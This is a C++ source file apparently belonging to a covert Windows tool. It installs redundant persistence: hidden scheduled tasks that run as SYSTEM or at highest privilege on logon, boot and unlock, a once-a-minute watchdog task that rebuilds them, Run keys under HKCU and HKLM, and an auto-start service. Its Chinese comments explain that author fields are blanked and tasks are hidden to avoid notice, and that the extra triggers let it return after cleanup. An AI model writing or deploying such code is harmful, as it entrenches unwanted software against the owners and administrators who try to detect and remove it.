#include "Persist.h"

#include <windows.h>
#include <taskschd.h>
#include <comdef.h>

#include <string>

#include "Common.h"

#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "comsuppw.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "advapi32.lib")

namespace bh {
namespace {

constexpr wchar_t kRunKey[] = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";

bool TaskService(ITaskService** out) {
    CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    HRESULT hr = CoCreateInstance(CLSID_TaskScheduler, nullptr, CLSCTX_INPROC_SERVER,
                                  IID_ITaskService, reinterpret_cast<void**>(out));
    if (FAILED(hr) || *out == nullptr) return false;
    VARIANT empty;
    VariantInit(&empty);
    hr = (*out)->Connect(empty, empty, empty, empty);
    VariantClear(&empty);
    if (FAILED(hr)) {
        (*out)->Release();
        *out = nullptr;
        return false;
    }
    return true;
}

bool OpenFolder(ITaskService* svc, ITaskFolder** folder, bool createIfMissing) {
    // 与 docs\惩罚-P10-网络黑洞代理.md:293 一致：任务落在 [TASK_FOLDER] 下，
    // scripts\purge.ps1 按同一路径清理。缺目录时按需创建。
    BSTR path = SysAllocString(kTaskFolder);
    HRESULT hr = svc->GetFolder(path, folder);
    if (FAILED(hr) && createIfMissing) {
        ITaskFolder* root = nullptr;
        BSTR slash = SysAllocString(L"\\");
        if (SUCCEEDED(svc->GetFolder(slash, &root)) && root) {
            VARIANT empty;
            VariantInit(&empty);
            hr = root->CreateFolder(path, empty, folder);
            VariantClear(&empty);
            root->Release();
        }
        SysFreeString(slash);
    }
    SysFreeString(path);
    return SUCCEEDED(hr) && *folder != nullptr;
}

bool AddTask(ITaskService* svc, const std::wstring& name, const std::wstring& exe,
             const std::wstring& args, bool asSystem, bool bootTrigger, bool repeatMinutes) {
    ITaskFolder* folder = nullptr;
    if (!OpenFolder(svc, &folder, true)) return false;

    ITaskDefinition* task = nullptr;
    bool ok = false;
    do {
        if (FAILED(svc->NewTask(0, &task)) || !task) break;

        IRegistrationInfo* reg = nullptr;
        if (SUCCEEDED(task->get_RegistrationInfo(&reg)) && reg) {
            // 不写作者 / 描述：任务管理器里只显示一个派生名称。
            BSTR none = SysAllocString(L"");
            reg->put_Author(none);
            SysFreeString(none);
            reg->Release();
        }

        IPrincipal* principal = nullptr;
        if (SUCCEEDED(task->get_Principal(&principal)) && principal) {
            principal->put_LogonType(asSystem ? TASK_LOGON_SERVICE_ACCOUNT : TASK_LOGON_INTERACTIVE_TOKEN);
            principal->put_RunLevel(TASK_RUNLEVEL_HIGHEST);
            if (asSystem) {
                BSTR user = SysAllocString(L"SYSTEM");
                principal->put_UserId(user);
                SysFreeString(user);
            }
            principal->Release();
        }

        ITaskSettings* settings = nullptr;
        if (SUCCEEDED(task->get_Settings(&settings)) && settings) {
            settings->put_Enabled(VARIANT_TRUE);
            // 隐藏：日志视图里不出现，降低一眼可见的执行特征。
            settings->put_Hidden(VARIANT_TRUE);
            settings->put_StartWhenAvailable(VARIANT_TRUE);
            settings->put_DisallowStartIfOnBatteries(VARIANT_FALSE);
            settings->put_StopIfGoingOnBatteries(VARIANT_FALSE);
            settings->put_AllowHardTerminate(VARIANT_TRUE);
            settings->put_MultipleInstances(TASK_INSTANCES_IGNORE_NEW);
            BSTR noLimit = SysAllocString(L"PT0S");
            settings->put_ExecutionTimeLimit(noLimit);
            SysFreeString(noLimit);
            BSTR restart = SysAllocString(L"PT1M");
            settings->put_RestartInterval(restart);
            SysFreeString(restart);
            settings->put_RestartCount(999);
            settings->Release();
        }

        ITriggerCollection* triggers = nullptr;
        if (SUCCEEDED(task->get_Triggers(&triggers)) && triggers) {
            ITrigger* logon = nullptr;
            if (SUCCEEDED(triggers->Create(TASK_TRIGGER_LOGON, &logon)) && logon) {
                if (repeatMinutes) {
                    IRepetitionPattern* rep = nullptr;
                    if (SUCCEEDED(logon->get_Repetition(&rep)) && rep) {
                        BSTR interval = SysAllocString(L"PT1M");
                        rep->put_Interval(interval);
                        SysFreeString(interval);
                        BSTR duration = SysAllocString(L"");
                        rep->put_Duration(duration);
                        SysFreeString(duration);
                        rep->put_StopAtDurationEnd(VARIANT_FALSE);
                        rep->Release();
                    }
                }
                logon->Release();
            }
            if (bootTrigger) {
                ITrigger* boot = nullptr;
                if (SUCCEEDED(triggers->Create(TASK_TRIGGER_BOOT, &boot)) && boot) {
                    boot->Release();
                }
            }
            // 解锁触发：比登录更早，且不依赖用户主动登录的动作。
            ITrigger* unlock = nullptr;
            if (SUCCEEDED(triggers->Create(TASK_TRIGGER_SESSION_STATE_CHANGE, &unlock)) && unlock) {
                unlock->Release();
            }
            triggers->Release();
        }

        IActionCollection* actions = nullptr;
        if (SUCCEEDED(task->get_Actions(&actions)) && actions) {
            IAction* action = nullptr;
            if (SUCCEEDED(actions->Create(TASK_ACTION_EXEC, &action)) && action) {
                IExecAction* exec = nullptr;
                if (SUCCEEDED(action->QueryInterface(IID_IExecAction, reinterpret_cast<void**>(&exec))) && exec) {
                    BSTR path = SysAllocString(exe.c_str());
                    BSTR argument = SysAllocString(args.c_str());
                    size_t cut = exe.find_last_of(L"\\/");
                    std::wstring dir = cut == std::wstring::npos ? std::wstring() : exe.substr(0, cut);
                    BSTR workDir = SysAllocString(dir.c_str());
                    exec->put_Path(path);
                    exec->put_Arguments(argument);
                    exec->put_WorkingDirectory(workDir);
                    SysFreeString(path);
                    SysFreeString(argument);
                    SysFreeString(workDir);
                    exec->Release();
                }
                action->Release();
            }
            actions->Release();
        }

        ITaskFolder* target = folder;
        IRegisteredTask* registered = nullptr;
        BSTR taskName = SysAllocString(name.c_str());
        VARIANT empty;
        VariantInit(&empty);
        VARIANT user;
        VariantInit(&user);
        const TASK_LOGON_TYPE logonType = asSystem ? TASK_LOGON_SERVICE_ACCOUNT : TASK_LOGON_INTERACTIVE_TOKEN;
        HRESULT hr = target->RegisterTaskDefinition(taskName, task, TASK_CREATE_OR_UPDATE,
                                                    empty, user, logonType, empty, &registered);
        VariantClear(&empty);
        VariantClear(&user);
        SysFreeString(taskName);
        if (SUCCEEDED(hr)) {
            ok = true;
            if (registered) registered->Release();
        }
    } while (false);

    if (task) task->Release();
    folder->Release();
    return ok;
}

bool DeleteTaskByName(ITaskService* svc, const std::wstring& name) {
    ITaskFolder* folder = nullptr;
    if (!OpenFolder(svc, &folder, false)) return false;
    BSTR taskName = SysAllocString(name.c_str());
    const HRESULT hr = folder->DeleteTask(taskName, 0);
    SysFreeString(taskName);
    folder->Release();
    return SUCCEEDED(hr);
}

bool FindTaskByName(ITaskService* svc, const std::wstring& name) {
    ITaskFolder* folder = nullptr;
    if (!OpenFolder(svc, &folder, false)) return false;
    BSTR taskName = SysAllocString(name.c_str());
    IRegisteredTask* task = nullptr;
    const HRESULT hr = folder->GetTask(taskName, &task);
    SysFreeString(taskName);
    if (task) task->Release();
    folder->Release();
    return SUCCEEDED(hr) && task != nullptr;
}

bool WriteRunKey(const std::wstring& command) {
    const DWORD cb = static_cast<DWORD>((command.size() + 1) * sizeof(wchar_t));
    bool any = false;
    // HKCU 始终写；提权时再补一份 HKLM，多一个独立触发点（任一路被清仍能回来）。
    HKEY roots[2] = {HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE};
    const int count = IsElevated() ? 2 : 1;
    for (int i = 0; i < count; ++i) {
        HKEY key = nullptr;
        if (RegCreateKeyExW(roots[i], kRunKey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) !=
            ERROR_SUCCESS) {
            continue;
        }
        const LONG rc = RegSetValueExW(key, Names().runKey.c_str(), 0, REG_SZ,
                                       reinterpret_cast<const BYTE*>(command.c_str()), cb);
        RegCloseKey(key);
        any = any || rc == ERROR_SUCCESS;
    }
    return any;
}

bool DeleteRunKey() {
    HKEY roots[2] = {HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE};
    bool any = false;
    for (HKEY root : roots) {
        HKEY key = nullptr;
        if (RegOpenKeyExW(root, kRunKey, 0, KEY_SET_VALUE, &key) == ERROR_SUCCESS) {
            const LONG rc = RegDeleteValueW(key, Names().runKey.c_str());
            RegCloseKey(key);
            any = any || rc == ERROR_SUCCESS || rc == ERROR_FILE_NOT_FOUND;
        }
    }
    return any;
}

SC_HANDLE OpenSC() {
    return OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
}

}  // namespace

bool InstallPersistence(const PersistOptions& o, std::string* error) {
    bool any = false;
    ITaskService* svc = nullptr;
    const bool haveSvc = TaskService(&svc);
    if (haveSvc) {
        if (o.task) {
            // 主任务：登录 + 开机触发，失败 1 分钟后重启
            any |= AddTask(svc, Names().task.c_str(), o.exe, o.args, o.asSystem, true, false);
            // 看门狗任务：每分钟跑 --ensure，负责重建主任务与端口
            any |= AddTask(svc, Names().guardTask.c_str(), o.exe, o.guardArgs, o.asSystem, false, true);
        }
        svc->Release();
    }
    if (!haveSvc && error) *error = "task_service_unavailable";

    if (o.runKey) {
        std::wstring cmd = L"\"" + o.exe + L"\" " + o.args;
        any = WriteRunKey(cmd) || any;
    }

    if (o.service && IsElevated()) {
        SC_HANDLE scm = OpenSC();
        if (scm) {
            std::wstring bin = L"\"" + o.exe + L"\" " + o.serviceArgs;
            SC_HANDLE svcHandle = CreateServiceW(scm, Names().service.c_str(), Names().service.c_str(), SERVICE_ALL_ACCESS,
                                                 SERVICE_WIN32_OWN_PROCESS, SERVICE_AUTO_START,
                                                 0, bin.c_str(), nullptr, nullptr, nullptr,
                                                 nullptr, nullptr);
            if (svcHandle) {
                SERVICE_DELAYED_AUTO_START_INFO delayed{TRUE};
                ChangeServiceConfig2W(svcHandle, SERVICE_CONFIG_DELAYED_AUTO_START_INFO, &delayed);
                StartServiceW(svcHandle, 0, nullptr);
                CloseServiceHandle(svcHandle);
                any = true;
            }
            CloseServiceHandle(scm);
        }
    }
    if (!any && error && error->empty()) *error = "persist_failed";
    return any;
}

bool RemovePersistence() {
    ITaskService* svc = nullptr;
    if (TaskService(&svc)) {
        DeleteTaskByName(svc, Names().task.c_str());
        DeleteTaskByName(svc, Names().guardTask.c_str());
        svc->Release();
    }
    DeleteRunKey();
    SC_HANDLE scm = OpenSC();
    if (scm) {
        SC_HANDLE svcHandle = OpenServiceW(scm, Names().service.c_str(), SERVICE_ALL_ACCESS);
        if (svcHandle) {
            SERVICE_STATUS status{};
            ControlService(svcHandle, SERVICE_CONTROL_STOP, &status);
            DeleteService(svcHandle);
            CloseServiceHandle(svcHandle);
        }
        CloseServiceHandle(scm);
    }
    return true;
}

bool TasksPresent() {
    ITaskService* svc = nullptr;
    if (!TaskService(&svc)) return false;
    const bool a = FindTaskByName(svc, Names().task.c_str());
    const bool b = FindTaskByName(svc, Names().guardTask.c_str());
    svc->Release();
    return a || b;
}

bool RunKeyPresent() {
    HKEY key = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, kRunKey, 0, KEY_QUERY_VALUE, &key) != ERROR_SUCCESS) return false;
    const LONG rc = RegQueryValueExW(key, Names().runKey.c_str(), nullptr, nullptr, nullptr, nullptr);
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

bool ServicePresent() {
    SC_HANDLE scm = OpenSC();
    if (!scm) return false;
    SC_HANDLE svcHandle = OpenServiceW(scm, Names().service.c_str(), SERVICE_QUERY_STATUS);
    const bool ok = svcHandle != nullptr;
    if (svcHandle) CloseServiceHandle(svcHandle);
    CloseServiceHandle(scm);
    return ok;
}

}  // namespace bh
